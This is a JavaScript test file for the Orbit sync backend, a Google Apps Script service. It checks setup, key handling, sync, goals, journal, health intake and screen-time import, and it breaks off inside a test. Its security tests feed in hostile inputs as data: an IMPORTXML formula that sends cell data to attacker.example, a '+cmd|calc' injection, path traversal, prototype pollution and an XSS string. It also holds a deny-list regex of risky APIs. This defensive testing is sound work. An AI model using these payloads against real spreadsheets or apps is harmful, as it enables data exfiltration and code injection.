// Runs the real Orbit backend sources (src/) against in-memory fakes:  npm test  (in v1/backend)
// The Orbit Health script (health/) has its own file, health.test.mjs.
import assert from 'node:assert/strict'
import { readdirSync, readFileSync } from 'node:fs'
import { beforeEach, describe, test } from 'node:test'
import { loadBackend, post } from '../tools/fakes.mjs'

let w // fake world
let key
const rows = (name) => w.cells(name).slice(1).filter((l) => l && l.some((v) => v !== '' && v !== undefined))
const header = (name) => w.cells(name)[0]
const col = (name, h) => rows(name).map((r) => r[header(name).indexOf(h)])

const area = (id, name, t = 1000) => ({ id, name, color: 'blue', icon: 'x', order: 0, updatedAt: t, deleted: 0, dirty: 1 })
const tracker = (id, name, areaId, t = 1000, extra = {}) => ({
  id, name, areaId, kind: 'duration', icon: 'x', polarity: 'good', showOnToday: true, archived: false, order: 0, createdAt: 1,
  updatedAt: t, deleted: 0, dirty: 1, ...extra,
})
const entry = (id, trackerId, date, value, t = 1000) => ({ id, trackerId, date, value, source: 'app', createdAt: t, updatedAt: t, deleted: 0, dirty: 1 })

const sync = (body) => post(w.ctx, { key, op: 'sync', ...body })

const addDays = (s, n) => new Date(Date.UTC(+s.slice(0, 4), +s.slice(5, 7) - 1, +s.slice(8, 10) + n)).toISOString().slice(0, 10)
const today = new Date().toISOString().slice(0, 10) // the fake script time zone formats in UTC
const day = (n) => addDays(today, n)
const hcol = (date, h) => rows('Health').find((r) => r[0] === date)?.[header('Health').indexOf(h)]

beforeEach(() => {
  w = loadBackend()
  w.ctx.setup()
  key = w.props.get('ORBIT_KEY')
})

describe('setup', () => {
  test('creates Orbit/Orbit DB with the tabs, a 64-char key and the weekly backup trigger', () => {
    assert.equal(key.length, 64)
    assert.deepEqual(w.tabs().map((t) => t.title), ['Areas', 'Trackers', 'Entries', 'Health', 'Settings', 'Goals', 'Journal', 'Screen time', 'To-dos'])
    assert.deepEqual(header('Entries').slice(-5), ['id', 'updatedAt', 'deleted', 'rev', 'data'])
    const db = w.files.get(w.props.get('ORBIT_SHEET_ID'))
    assert.equal(w.files.get(db.parents[0]).name, 'Orbit')
    assert.equal(w.triggers.length, 1)
    assert.match(w.logs.join('\n'), /Your key/)
  })

  test('running it again keeps the key, the sheet and the trigger', () => {
    const id = w.props.get('ORBIT_SHEET_ID')
    w.ctx.setup()
    assert.equal(w.props.get('ORBIT_KEY'), key)
    assert.equal(w.props.get('ORBIT_SHEET_ID'), id)
    assert.equal(w.triggers.length, 1)
  })
})

describe('security', () => {
  test('the manifest asks only for per-file Drive access and triggers', () => {
    const m = JSON.parse(readFileSync(new URL('../src/appsscript.json', import.meta.url)))
    assert.deepEqual(m.oauthScopes, ['https://www.googleapis.com/auth/drive.file', 'https://www.googleapis.com/auth/script.scriptapp'])
    assert.equal(m.webapp.executeAs, 'USER_DEPLOYING')
  })

  test('the sources use no broad service and make no network call', () => {
    const SRC = new URL('../src/', import.meta.url)
    const files = readdirSync(SRC).filter((f) => f.endsWith('.js'))
    assert.ok(files.length >= 5)
    for (const f of files) {
      const src = readFileSync(new URL(f, SRC), 'utf8')
        .replace(/\/\*[\s\S]*?\*\//g, '')
        .replace(/^\s*\/\/.*$/gm, '')
      assert.doesNotMatch(src, /\b(SpreadsheetApp|DriveApp|GmailApp|MailApp|CalendarApp|DocumentApp|UrlFetchApp|eval|Function\()\b/, f)
      assert.doesNotMatch(src, /https?:\/\//, `${f} contains a URL`)
    }
  })

  test('rejects a missing or wrong key with the same answer', () => {
    assert.equal(post(w.ctx, { op: 'ping' }).error, 'unauthorized')
    assert.equal(post(w.ctx, { key: key.slice(0, -1) + 'x', op: 'ping' }).error, 'unauthorized')
    assert.equal(post(w.ctx, { key: 12345, op: 'ping' }).error, 'unauthorized')
    assert.equal(JSON.parse(w.ctx.doPost({ postData: { contents: 'null' } }).getContent()).error, 'unauthorized')
    assert.equal(JSON.parse(w.ctx.doPost({ postData: { contents: '{not json' } }).getContent()).error, 'bad-request')
    assert.equal(post(w.ctx, { key, op: 'ping' }).ok, true)
  })

  test('doGet exposes no data', () => {
    const r = JSON.parse(w.ctx.doGet().getContent())
    assert.deepEqual(Object.keys(r).sort(), ['app', 'ok', 'ready', 'version'])
  })

  test('rotateKey invalidates the old key', () => {
    w.ctx.rotateKey()
    assert.equal(post(w.ctx, { key, op: 'ping' }).error, 'unauthorized')
  })

  test('formula-looking text is written raw, never as a formula', () => {
    const evil = '=IMPORTXML("https://attacker.example/?d="&A2,"//x")'
    sync({ push: { trackers: [tracker('t1', evil, 'a1')], entries: [{ ...entry('e1', 't1', '2026-12-01', 1), note: '+cmd|calc' }] } })
    assert.ok(w.calls.valueWrites.length > 0)
    assert.ok(w.calls.valueWrites.every((o) => o === 'RAW'))
    assert.deepEqual(col('Trackers', 'Name'), [evil])
    assert.deepEqual(col('Entries', 'Note'), ['+cmd|calc'])
  })

  test('rejects malformed ids, dates, timestamps and oversized records', () => {
    const r = sync({
      push: {
        entries: [
          entry('../etc', 't1', '2026-12-01', 1),
          entry('=A1', 't1', '2026-12-01', 1),
          { ...entry('ok-1', 't1', '2026-12-01', 1), updatedAt: 'soon' },
          { ...entry('big', 't1', '2026-12-01', 1), note: 'x'.repeat(50000) },
          entry('ok-2', 't1', '2026-12-01', 1),
        ],
        health: [{ date: '2026-12-01; DROP', sleepMin: 1, updatedAt: 1 }],
      },
    })
    assert.equal(r.accepted, 1)
    assert.deepEqual(col('Entries', 'id'), ['ok-2'])
    assert.equal(rows('Health').length, 0)
  })

  test('odd field values cannot break the sheet write', () => {
    const r = sync({
      push: {
        trackers: [tracker('t1', 'Odd', 'a1', 1000, { unit: { x: 1 }, kind: 'number', goal: { target: [1], per: {} } })],
        entries: [{ ...entry('e1', 't1', '2026-12-01', 1), value: { $gt: 1 }, note: ['a'], start: 'yesterday' }],
        health: [{ date: '2026-12-01', sleepMin: 'lots', updatedAt: 1 }],
        areas: [{ ...area('a1', 'Proto'), ['__proto__']: { polluted: 1 } }],
      },
    })
    assert.equal(r.accepted, 4)
    assert.deepEqual(col('Entries', 'Value'), [''])
    assert.equal(({}).polluted, undefined)
    assert.equal(sync({ since: 0 }).changes.entries[0].value.$gt, 1, 'the record itself is kept as sent')
  })

  test('internal errors do not leak details', () => {
    w.files.get(w.props.get('ORBIT_SHEET_ID')).trashed = true
    const r = post(w.ctx, { key, op: 'ping' })
    assert.equal(r.error, 'server-error')
    assert.match(w.logs.join('\n'), /ERROR/)
  })
})

describe('sync', () => {
  test('stores pushed records with readable columns and strips the dirty flag', () => {
    const r = sync({
      since: 0,
      push: {
        areas: [area('a1', 'Study')],
        trackers: [tracker('t1', 'Reading', 'a1')],
        entries: [entry('e1', 't1', '2026-12-01', 30), { ...entry('e2', 't1', '2026-12-02', 45), start: Date.parse('2026-12-02T08:00:00Z') }],
      },
    })
    assert.equal(r.ok, true)
    assert.equal(r.accepted, 4)
    assert.deepEqual(r.changes, {}, 'own writes are not echoed back')
    assert.equal(r.rev, 4)
    assert.deepEqual(col('Entries', 'Tracker'), ['Reading', 'Reading'])
    assert.deepEqual(col('Entries', 'Area'), ['Study', 'Study'])
    assert.deepEqual(col('Entries', 'Unit'), ['min', 'min'])
    assert.deepEqual(col('Entries', 'Start'), ['', '2026-12-02 08:00'])
    assert.deepEqual(col('Trackers', 'Area'), ['Study'])
    assert.equal('dirty' in JSON.parse(col('Entries', 'data')[0]), false)
    const ping = post(w.ctx, { key, op: 'ping' })
    assert.deepEqual(ping.counts, { areas: 1, trackers: 1, entries: 2, health: 0, settings: 0, goals: 0, journal: 0, screen: 0, todos: 0 })
    assert.equal(ping.version, 5)
    assert.match(ping.sheetUrl, /^https:\/\/docs\.google\.com\/spreadsheets\//)
  })

  test('one sync makes a single value write, however many rows change', () => {
    const base = Array.from({ length: 60 }, (_, i) => entry(`e${i}`, 't1', '2026-12-01', i, 1000))
    sync({ push: { entries: base } })
    const before = w.calls.valueWrites.length
    sync({ push: { entries: base.map((e) => ({ ...e, value: e.value + 100, updatedAt: 2000 })) } })
    assert.equal(w.calls.valueWrites.length - before, 1)
    assert.deepEqual(col('Entries', 'Value'), base.map((e) => e.value + 100))
  })

  test('the grid grows when a tab passes 1000 rows', () => {
    const batch = (from) => Array.from({ length: 1000 }, (_, i) => entry(`e${from + i}`, 't1', '2026-12-01', 1))
    sync({ push: { entries: batch(0) } })
    sync({ push: { entries: batch(1000) } })
    assert.equal(rows('Entries').length, 2000)
    assert.ok(w.calls.structural.includes('appendDimension'))
  })

  test('a second device pulls everything, then only what is new', () => {
    sync({ push: { areas: [area('a1', 'Study')], entries: [entry('e1', 't1', '2026-12-01', 30)] } })
    const first = sync({ since: 0 })
    assert.deepEqual(first.changes.areas.map((a) => a.id), ['a1'])
    assert.deepEqual(first.changes.entries.map((e) => e.id), ['e1'])
    assert.equal(first.more, false)
    assert.deepEqual(sync({ since: first.rev }).changes, {})
    sync({ since: first.rev, push: { entries: [entry('e2', 't1', '2026-12-02', 10, 2000)] } })
    assert.deepEqual(sync({ since: first.rev }).changes.entries.map((e) => e.id), ['e2'])
  })

  test('last write wins per record; the losing device gets the stored copy back', () => {
    sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 30, 5000)] } })
    const stale = sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 99, 4000)] } })
    assert.equal(stale.accepted, 0)
    assert.equal(stale.rejected.entries[0].value, 30)
    assert.equal(sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 77, 5000)] } }).accepted, 0, 'equal timestamps keep the stored copy')
    assert.equal(sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 60, 6000)] } }).accepted, 1)
    assert.deepEqual(col('Entries', 'Value'), [60])
    assert.equal(rows('Entries').length, 1, 'updated in place, not appended')
  })

  test('deletes travel as tombstones', () => {
    sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 30, 1000)] } })
    const before = sync({ since: 0 }).rev
    sync({ push: { entries: [{ ...entry('e1', 't1', '2026-12-01', 30, 2000), deleted: 1 }] } })
    assert.equal(sync({ since: before }).changes.entries[0].deleted, 1)
    assert.deepEqual(col('Entries', 'deleted'), [1])
  })

  test('large histories come in pages, including bulk-read pages', () => {
    sync({ push: { entries: Array.from({ length: 65 }, (_, i) => entry(`e${i}`, 't1', '2026-12-01', i)) } })
    const seen = []
    let since = 0
    let pages = 0
    for (;;) {
      const r = sync({ since, limit: 30 })
      seen.push(...(r.changes.entries ?? []).map((e) => e.id))
      since = r.rev
      pages++
      if (!r.more) break
    }
    assert.equal(pages, 3)
    assert.equal(new Set(seen).size, 65)
  })

  test('the same id twice in one push keeps the later copy', () => {
    sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 1, 1000), entry('e1', 't1', '2026-12-01', 2, 2000)] } })
    assert.deepEqual(col('Entries', 'Value'), [2])
  })

  test('renaming a tracker or an area refreshes the readable names', () => {
    sync({ push: { areas: [area('a1', 'Study')], trackers: [tracker('t1', 'Reading', 'a1')], entries: [entry('e1', 't1', '2026-12-01', 30)] } })
    sync({ push: { trackers: [tracker('t1', 'Books', 'a1', 2000)] } })
    assert.deepEqual(col('Entries', 'Tracker'), ['Books'])
    sync({ push: { areas: [area('a1', 'Learning', 3000)] } })
    assert.deepEqual(col('Entries', 'Area'), ['Learning'])
    assert.deepEqual(col('Trackers', 'Area'), ['Learning'])
  })

  test('health rows are keyed by date', () => {
    const day = { date: '2026-12-02', sleepMin: 450, deepMin: 80, source: 'google-health', updatedAt: 1000, deleted: 0 }
    sync({ push: { health: [day] } })
    sync({ push: { health: [{ ...day, sleepMin: 480, updatedAt: 2000 }] } })
    assert.equal(rows('Health').length, 1)
    assert.deepEqual(col('Health', 'Sleep (h)'), [8])
  })

  test('goals get readable columns in the units of their tracker', () => {
    const goal = (id, extra) => ({ id, title: 'G', kind: 'amount', linked: [], startDate: '2026-12-01', createdAt: 1, order: 0, updatedAt: 1000, deleted: 0, dirty: 1, ...extra })
    sync({
      push: {
        areas: [area('a1', 'Study')],
        trackers: [tracker('t1', 'Italian', 'a1'), tracker('m1', 'Front lever', 'a1', 1000, { kind: 'metric', format: 'seconds' }), tracker('c1', 'Pages', 'a1', 1000, { kind: 'count', unit: 'pages' })],
        goals: [
          goal('g1', { title: '100 hours of Italian', trackerId: 't1', target: 6000, deadline: '2027-06-30', linked: ['t1', 'gone'] }),
          goal('g2', { title: '10 s front lever', kind: 'value', trackerId: 'm1', target: 70 }),
          goal('g3', { title: '5000 pages', trackerId: 'c1', target: 5000, doneAt: '2026-12-10' }),
          goal('g4', { title: 'Italian C1', kind: 'milestone', steps: [{ id: 's1', title: 'B2', doneAt: '2026-12-01' }, { id: 's2', title: 'C1' }], archivedAt: '2026-12-12' }),
        ],
      },
    })
    assert.deepEqual(col('Goals', 'Title'), ['100 hours of Italian', '10 s front lever', '5000 pages', 'Italian C1'])
    assert.deepEqual(col('Goals', 'Type'), ['total', 'record', 'total', 'steps'])
    assert.deepEqual(col('Goals', 'Target'), ['100 h', '1:10', '5000 pages', ''])
    assert.deepEqual(col('Goals', 'Linked habits'), ['Italian, gone', '', '', ''])
    assert.deepEqual(col('Goals', 'Steps'), ['', '', '', '1 / 2'])
    assert.deepEqual(col('Goals', 'Status'), ['active', 'active', 'done', 'archived'])
    sync({ push: { trackers: [tracker('t1', 'Italiano', 'a1', 2000)] } })
    assert.deepEqual(col('Goals', 'Tracker')[0], 'Italiano')
    assert.deepEqual(col('Goals', 'Linked habits')[0], 'Italiano, gone')
    assert.equal(sync({ since: 0 }).changes.goals.length, 4)
  })

  test('an Orbit DB from before goals gets the Goals tab on the next sync', () => {
    sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 30)] } })
    const book = w.books.get(w.props.get('ORBIT_SHEET_ID'))
    book.sheets = book.sheets.filter((s) => s.properties.title !== 'Goals')
    const r = sync({ since: 0, push: { goals: [{ id: 'g1', title: 'Run a marathon', kind: 'milestone', updatedAt: 5, deleted: 0 }] } })
    assert.equal(r.accepted, 1)
    assert.equal(r.version, 5)
    assert.deepEqual(col('Goals', 'Title'), ['Run a marathon'])
    assert.deepEqual(col('Entries', 'id'), ['e1'])
  })

  test('journal entries get a readable row with a word count; text stays raw', () => {
    const j = (id, extra) => ({ id, date: '2026-12-20', text: '', createdAt: 1, updatedAt: 1000, deleted: 0, dirty: 1, ...extra })
    sync({
      push: {
        journal: [
          j('j1', { text: 'A long day.\n\nTired but  happy.', feelings: 'calm' }),
          j('j2', { date: '2026-12-21', text: '=HYPERLINK("http://x")', plans: 'Gym at 7, then study' }),
        ],
      },
    })
    assert.deepEqual(col('Journal', 'Date'), ['2026-12-20', '2026-12-21'])
    assert.deepEqual(col('Journal', 'Words'), [7, 6])
    assert.deepEqual(col('Journal', 'Text'), ['A long day.\n\nTired but  happy.', '=HYPERLINK("http://x")'])
    assert.deepEqual(col('Journal', 'Plans'), ['', 'Gym at 7, then study'])
    assert.deepEqual(sync({ since: 0 }).changes.journal.map((r) => r.id), ['j1', 'j2'])
    // a very long entry: the readable cell is cut, the data cell keeps everything
    sync({ push: { journal: [j('j3', { text: 'word '.repeat(6000), updatedAt: 2000 })] } })
    assert.equal(col('Journal', 'Text')[2].length, 5001)
    assert.equal(sync({ since: 0 }).changes.journal.find((r) => r.id === 'j3').text.length, 30000)
  })

  test('chores show how often they come back on the Trackers tab', () => {
    sync({
      push: {
        areas: [area('a1', 'Home')],
        trackers: [
          tracker('t1', 'Haircut', 'a1', 1000, { kind: 'check', showOnToday: false, every: { n: 5, unit: 'week' } }),
          tracker('t2', 'Plants', 'a1', 1000, { kind: 'check', showOnToday: false, every: { n: 1, unit: 'day' } }),
          tracker('t3', 'Gym', 'a1'),
          tracker('t4', 'Odd', 'a1', 1000, { every: { n: 'x', unit: 'year' } }),
        ],
      },
    })
    assert.deepEqual(col('Trackers', 'Every'), ['every 5 weeks', 'every day', '', ''])
  })

  test('an Orbit DB from before the journal gets the Journal tab on the next sync', () => {
    sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 30)] } })
    const book = w.books.get(w.props.get('ORBIT_SHEET_ID'))
    book.sheets = book.sheets.filter((s) => s.properties.title !== 'Journal')
    const r = sync({ since: 0, push: { journal: [{ id: 'j1', date: '2026-12-21', text: 'Hello', updatedAt: 5, deleted: 0 }] } })
    assert.equal(r.accepted, 1)
    assert.deepEqual(col('Journal', 'Text'), ['Hello'])
    assert.deepEqual(col('Entries', 'id'), ['e1'])
  })

  test('ignores junk payloads and unknown ops', () => {
    assert.equal(sync({ push: { entries: [{ value: 1, updatedAt: 1 }, null, 7, [1]] } }).accepted, 0)
    assert.equal(sync({ push: 'nope' }).ok, true)
    assert.equal(sync({ push: { entries: 'nope' } }).ok, true)
    assert.equal(post(w.ctx, { key, op: 'drop-tables' }).error, 'unknown-op')
  })
})

describe('health intake (Orbit Health → backend)', () => {
  const push = (body, k = w.props.get('ORBIT_HEALTH_KEY')) => post(w.ctx, { key: k, op: 'healthPush', ...body })
  const night = (extra = {}) => ({ sleepMin: 420, deepMin: 80, sleepStart: Date.parse(`${day(-2)}T22:00:00Z`), sleepEnd: Date.parse(`${day(-1)}T05:30:00Z`), restingHr: 54, ...extra })
  const ALL = ['sleep', 'restingHr', 'hrv', 'spo2', 'breathRate', 'skinTemp', 'steps', 'weight']

  test('showHealthKey makes one 64-hex key; each key works only for its own ops', () => {
    assert.equal(push({ error: null }, 'x'.repeat(64)).error, 'unauthorized', 'no health key yet')
    assert.equal(push({ error: null }, key).error, 'unauthorized', 'the app key cannot push health data')
    w.ctx.showHealthKey()
    const hk = w.props.get('ORBIT_HEALTH_KEY')
    assert.match(hk, /^[0-9a-f]{64}$/)
    assert.notEqual(hk, key)
    w.ctx.showHealthKey()
    assert.equal(w.props.get('ORBIT_HEALTH_KEY'), hk, 'running it again keeps the key')

    assert.equal(push({ error: null }).ok, true)
    assert.equal(push({ error: null }, key).error, 'unauthorized')
    for (const op of ['ping', 'sync', 'health', 'nope']) assert.equal(post(w.ctx, { key: hk, op }).error, 'unauthorized', op)
    assert.equal(post(w.ctx, { key: hk, op: 'sync', push: { health: [{ date: day(-1), sleepMin: 1, updatedAt: 9e12 }] } }).error, 'unauthorized')

    w.ctx.resetHealthKey()
    assert.equal(push({ error: null }, hk).error, 'unauthorized', 'reset invalidates the old key')
    w.ctx.removeHealthKey()
    assert.equal(push({ error: null }, hk).error, 'unauthorized')
    assert.equal(w.ctx.healthStatus_().enabled, false)
  })

  test('stores the window: range-checked numbers only, unknown fields and stray dates dropped', () => {
    w.ctx.showHealthKey()
    const r = push({
      error: null,
      from: day(-3),
      to: day(1),
      ok: [...ALL, 'evil', 7],
      days: {
        [day(-1)]: night({ restingHr: 900, hrv: '45', spo2: 97.2, note: '=IMPORTXML("https://attacker.example","//x")', __proto__: { polluted: 1 } }),
        [day(-2)]: { steps: 12000, weightKg: -5, sleepEnd: 1e20 },
        [day(-9)]: night(),
        [day(3)]: night(),
        '2026-1-1': night(),
      },
    })
    assert.deepEqual(r, { ok: true, written: 2, latest: day(-1) })
    assert.deepEqual(rows('Health').map((x) => x[0]).sort(), [day(-2), day(-1)])
    assert.equal(hcol(day(-1), 'Sleep (h)'), 7)
    assert.equal(hcol(day(-1), 'Resting HR'), '', 'out of range')
    assert.equal(hcol(day(-1), 'HRV'), '', 'not a number')
    assert.equal(hcol(day(-1), 'SpO2'), 97.2)
    assert.equal(hcol(day(-2), 'Steps'), 12000)
    assert.equal(hcol(day(-2), 'Weight (kg)'), '')
    const stored = JSON.parse(hcol(day(-1), 'data'))
    assert.deepEqual(Object.keys(stored).sort(), ['date', 'deepMin', 'deleted', 'sleepEnd', 'sleepMin', 'sleepStart', 'source', 'spo2', 'updatedAt'])
    assert.equal(({}).polluted, undefined)
    assert.equal(sync({ since: 0 }).changes.health.length, 2, 'devices get the rows through the normal sync')
  })

  test('malformed windows are refused as a whole', () => {
    w.ctx.showHealthKey()
    const bad = [
      { from: day(-200), to: day(1), days: {} },
      { from: day(1), to: day(5), days: {} },
      { from: day(-1), to: day(-1), days: {} },
      { from: day(-1), to: 'tomorrow', days: {} },
      { from: day(-1), to: day(1), days: [night()] },
      { from: day(-1), to: day(1), days: 'x' },
      { from: day(-1), to: day(1), days: Object.fromEntries(Array.from({ length: 131 }, (_, i) => [`x${i}`, {}])) },
    ]
    for (const b of bad) assert.equal(push({ error: null, ...b }).error, 'bad-request', JSON.stringify(b).slice(0, 60))
    assert.equal(rows('Health').length, 0)
  })

  test('a group that was not read keeps its values; a date with nothing left is deleted', () => {
    w.ctx.showHealthKey()
    push({ from: day(-2), to: day(0), ok: ALL, days: { [day(-1)]: night({ steps: 8000 }) } })
    push({ error: 'health-partial', from: day(-2), to: day(0), ok: ['sleep', 'steps'], days: { [day(-1)]: { sleepMin: 430, steps: 9000 } } })
    assert.equal(hcol(day(-1), 'Resting HR'), 54, 'restingHr was not read this time')
    assert.equal(hcol(day(-1), 'Steps'), 9000)
    assert.equal(hcol(day(-1), 'Deep (min)'), '', 'sleep was read: a missing value means gone')
    const rev = w.props.get('ORBIT_REV')
    push({ from: day(-2), to: day(0), ok: ['sleep', 'steps'], days: { [day(-1)]: { sleepMin: 430, steps: 9000 } } })
    assert.equal(w.props.get('ORBIT_REV'), rev, 'unchanged values write nothing')
    push({ from: day(-2), to: day(0), ok: ALL, days: {} })
    assert.equal(hcol(day(-1), 'deleted'), 1)
  })

  test('the status keeps times and short codes only; off switches it off', () => {
    w.ctx.showHealthKey()
    assert.deepEqual({ ...w.ctx.healthStatus_() }, { enabled: false, lastRun: null, lastOk: null, error: null, latest: null })
    push({ error: 'health-auth' })
    let st = post(w.ctx, { key, op: 'ping' }).health
    assert.equal(st.enabled, true)
    assert.equal(st.error, 'health-auth')
    assert.equal(st.lastOk, null)
    assert.equal(typeof st.lastRun, 'number')
    push({ error: '<img src=x onerror=alert(1)>' })
    st = sync({ since: 0 }).health
    assert.equal(st.error, null)
    assert.equal(typeof st.lastOk, 'number')
    assert.deepEqual(Object.keys(st).sort(), ['enabled', 'error', 'lastOk', 'lastRun', 'latest'])
    push({ off: true })
    assert.equal(w.ctx.healthStatus_().enabled, false)
  })
})

describe('screen time (iPhone shortcut → backend)', () => {
  const makeKey = (action = 'get') => post(w.ctx, { key, op: 'screenKey', action }).key
  const push = (text, k = w.props.get('ORBIT_SCREEN_KEY')) => post(w.ctx, { key: k, op: 'screenPush', text })
  const stored = (date) => JSON.parse(rows('Screen time').find((r) => r[0] === date)[header('Screen time').indexOf('data')])

  test('the app key makes, replaces and removes the screen key; each key works only for its own ops', () => {
    assert.equal(push('# x', 'x'.repeat(64)).error, 'unauthorized', 'no screen key yet')
    assert.equal(push('# x', '').error, 'unauthorized', 'an empty key never matches a missing one')
    const sk = makeKey()
    assert.match(sk, /^[0-9a-f]{64}$/)
    assert.notEqual(sk, key)
    assert.equal(makeKey(), sk, 'asking again keeps it')

    assert.equal(push('').ok, true)
    assert.equal(push('', key).error, 'unauthorized', 'the app key cannot push screen time')
    for (const op of ['ping', 'sync', 'screenKey', 'healthPush', 'nope', 'constructor', '__proto__']) assert.equal(post(w.ctx, { key: sk, op, action: 'get' }).error, 'unauthorized', op)
    w.ctx.showHealthKey()
    assert.equal(push('', w.props.get('ORBIT_HEALTH_KEY')).error, 'unauthorized')
    assert.equal(post(w.ctx, { key: sk, op: 'healthPush', error: null }).error, 'unauthorized')
    assert.equal(post(w.ctx, { key, op: 'screenKey', action: 'dump' }).error, 'bad-request')

    const next = makeKey('new')
    assert.notEqual(next, sk)
    assert.equal(push('', sk).error, 'unauthorized', 'a new key invalidates the old one')
    assert.equal(makeKey('off'), null)
    assert.equal(push('', next).error, 'unauthorized')
    assert.equal(w.ctx.screenStatus_().enabled, false)
    makeKey()
    w.ctx.removeScreenKey()
    assert.equal(w.props.has('ORBIT_SCREEN_KEY'), false)
  })

  test('stores one row per day: apps by name, websites only as a sum outside the total', () => {
    makeKey()
    const r = push(`# ${day(-1)}\r\nInstagram | 52m\r\n\u200eWhatsApp | 1h 4m\r\nBooking.com | 5m\r\nlorant22.github.io | 26m\r\nen.wikipedia.org | 4m\r\nClock | 20s\r\n\r\n# ${day(-2)}\r\nNotes | 14m`)
    assert.deepEqual(r, { ok: true, days: 2, written: 2, skipped: 0 })
    assert.deepEqual(col('Screen time', 'Date'), [day(-2), day(-1)])
    assert.deepEqual(col('Screen time', 'Total (h)'), [0.23, 2.02])
    assert.deepEqual(col('Screen time', 'Top apps (min)'), ['Notes 14', 'WhatsApp 64, Instagram 52, Booking.com 5'])
    assert.deepEqual(col('Screen time', 'Websites (min)'), [0, 30])
    assert.deepEqual(stored(day(-1)).apps, [{ name: 'WhatsApp', min: 64 }, { name: 'Instagram', min: 52 }, { name: 'Booking.com', min: 5 }])
    assert.equal(JSON.stringify([...w.cells('Screen time')]).includes('github'), false, 'no website name is kept anywhere')
    assert.deepEqual(sync({ since: 0 }).changes.screen.map((x) => x.date), [day(-2), day(-1)], 'devices get the rows through the normal sync')
  })

  test('a later report of a day replaces it; the same or an empty one changes nothing', () => {
    makeKey()
    push(`# ${day(0)}\nNotes | 14m`)
    const rev = w.props.get('ORBIT_REV')
    assert.equal(push(`# ${day(0)}\nNotes | 14m`).written, 0)
    assert.equal(push(`# ${day(0)}\n`).days, 0)
    assert.equal(w.props.get('ORBIT_REV'), rev)
    assert.equal(push(`# ${day(0)}\nNotes | 20m\nMaps | 3m`).written, 1)
    assert.equal(rows('Screen time').length, 1)
    assert.equal(stored(day(0)).totalMin, 23)
    push(`# ${day(0)}\nNotes | 1m\n# ${day(0)}\nNotes | 30m`)
    assert.equal(stored(day(0)).totalMin, 30, 'the same day twice in one text: the later block counts, nothing adds up')
  })

  test('reads the time formats iOS may use and refuses unclear ones', () => {
    const s = w.ctx.screenSeconds_
    const good = {
      '26m': 1560, '1h 5m': 3900, '1h5m': 3900, '1 hr, 5 min': 3900, '2 hours 3 minutes': 7380, '1 hour and 1 second': 3601, '45s': 45,
      '1 ó 5 p': 3900, '2 óra 3 perc': 7380, '10 mp': 10, '0:26:10': 1570, '1.5 h': 5400, '1,5 min': 90, PT1H5M: 3900, PT40S: 40, '1 hr. 5 min.': 3900,
    }
    for (const [t, sec] of Object.entries(good)) assert.equal(s(t), sec, t)
    for (const t of ['', '26', '1:05', 'm', 'soon', '5 apples', '1h 5', '1h x', '-5m', 'PT', '12 constructor', '1h 5m!']) assert.equal(s(t), null, t)
  })

  test('reads the list exactly as iOS 27 writes it: "Name (51m)"', () => {
    makeKey()
    const r = push(`# ${day(-1)}\nMessenger (51m)\nBrave (1h 41m)\nBambu Handy (13m)\nWeb (2m)\nlorant22.github.io (2m)\nCamera (50s)\nPhone (5s)\nNotes (beta) (4m)\nA | b (3m)\nTimer (5 min)`)
    assert.deepEqual(r, { ok: true, days: 1, written: 1, skipped: 0 })
    assert.deepEqual(stored(day(-1)).apps.map((a) => [a.name, a.min]), [
      ['Brave', 101], ['Messenger', 51], ['Bambu Handy', 13], ['Timer', 5], ['Notes (beta)', 4], ['A | b', 3], ['Web', 2], ['Camera', 1],
    ])
    assert.equal(stored(day(-1)).webMin, 2, 'the Orbit site is a website, its time is already in "Web"')
    assert.equal(push(`# ${day(-1)}\nNotes (beta)\n(5m)\nNotes ()\nNotes (soon)\nNotes (5m`).skipped, 5)
  })

  test('works without a separator; lines it cannot read are counted, not guessed', () => {
    makeKey()
    const r = push(`Early 5m\n# ${day(-1)}\nNotes 1h 5m\n7 Minute Workout 12m\nLevel 5 3m\nA | b | 2m\nTabbed\t4m\nBroken\nBroken | soon\n| 5m\n${'x'.repeat(300)} | 5m`)
    assert.deepEqual(stored(day(-1)).apps.map((a) => [a.name, a.min]), [['Notes', 65], ['7 Minute Workout', 12], ['Tabbed', 4], ['Level 5', 3], ['A | b', 2]])
    assert.equal(r.skipped, 5)
    assert.equal(w.ctx.screenStatus_().skipped, 5)
  })

  test('days out of range, impossible days and impossible totals are dropped', () => {
    makeKey()
    const text = [day(-46), day(2), '2026-02-31', 'today', "'; DROP"].map((d) => `# ${d}\nNotes | 5m`).join('\n')
    assert.deepEqual(push(text), { ok: true, days: 0, written: 0, skipped: 10 })
    assert.equal(push(`# ${day(-1)}\nNotes | 20h\nMaps | 5h`).days, 0)
    assert.equal(rows('Screen time').length, 0)
    for (const bad of [undefined, 5, ['x'], 'x'.repeat(200001)]) assert.equal(push(bad).error, 'bad-request')
  })

  test('odd names are only text: formulas stay raw, object keys do no harm', () => {
    makeKey()
    push(`# ${day(-1)}\n=IMPORTXML("https://attacker.example","//x") | 5m\n__proto__ | 4m\nconstructor | 3m\n${'N'.repeat(90)} | 2m`)
    assert.ok(w.calls.valueWrites.every((o) => o === 'RAW'))
    assert.deepEqual(stored(day(-1)).apps.map((a) => a.name), ['=IMPORTXML("https://attacker.example","//x")', '__proto__', 'constructor', 'N'.repeat(60)])
    assert.equal(({}).min, undefined)
  })

  test('a full import stays small: at most 80 apps by name, everything in the total', () => {
    makeKey()
    const text = Array.from({ length: 28 }, (_, d) => `# ${day(-d)}\n` + Array.from({ length: 120 }, (_, i) => `App number ${i} | ${1 + (i % 9)}m`).join('\n')).join('\n')
    const before = w.calls.valueWrites.length
    assert.equal(push(text).written, 28)
    assert.equal(w.calls.valueWrites.length - before, 1, 'one write for all days')
    const d = stored(day(-3))
    assert.equal(d.apps.length, 80)
    assert.equal(d.totalMin, Array.from({ length: 120 }, (_, i) => 1 + (i % 9)).reduce((a, b) => a + b, 0))
    assert.ok(JSON.stringify(d).length < 10000)
  })

  test('the status holds times and counts, never app names', () => {
    assert.deepEqual({ ...post(w.ctx, { key, op: 'ping' }).screen }, { enabled: false, lastRun: null, latest: null, days: null, skipped: null })
    makeKey()
